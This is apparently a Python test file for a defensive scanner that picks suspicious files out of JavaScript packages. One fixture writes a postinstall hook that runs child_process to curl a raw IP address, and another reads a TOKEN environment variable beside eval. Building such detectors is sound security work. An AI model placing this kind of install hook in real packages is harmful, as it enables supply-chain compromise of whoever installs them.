"""File selection/slicing: suspicious files in, benign files out, slices bounded."""

from __future__ import annotations

from pathlib import Path

from sentryd.analysis.llm.select import select_suspicious_files


def test_selects_suspicious_skips_benign(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text(
        '{"scripts": {"postinstall": "node hook.js"}}', encoding="utf-8"
    )
    (tmp_path / "hook.js").write_text(
        "const cp = require('child_process');\ncp.exec('curl http://1.2.3.4/c');\n",
        encoding="utf-8",
    )
    (tmp_path / "clean.js").write_text("module.exports = (a, b) => a + b;\n", encoding="utf-8")

    paths = {f.path for f in select_suspicious_files(tmp_path)}
    assert "package.json" in paths  # install hook
    assert "hook.js" in paths  # child_process + raw-IP network
    assert "clean.js" not in paths  # benign — must stay out


def test_reason_names_categories(tmp_path: Path) -> None:
    (tmp_path / "x.js").write_text(
        "require('https');\nprocess.env.TOKEN;\neval('1');\n", encoding="utf-8"
    )
    selected = select_suspicious_files(tmp_path)
    reason = next(f.reason for f in selected if f.path == "x.js")
    assert "outbound-network" in reason
    assert "credential-access" in reason
    assert "obfuscation" in reason


def test_empty_on_clean_directory(tmp_path: Path) -> None:
    (tmp_path / "a.js").write_text("export const x = 1;\n", encoding="utf-8")
    assert select_suspicious_files(tmp_path) == []


def test_minified_blob_is_truncated(tmp_path: Path) -> None:
    (tmp_path / "m.js").write_text("eval(" + "a" * 5000 + ")", encoding="utf-8")
    selected = select_suspicious_files(tmp_path, per_file_bytes=100)
    blob = next(f for f in selected if f.path == "m.js")
    assert blob.truncated is True
    assert len(blob.content) <= 100
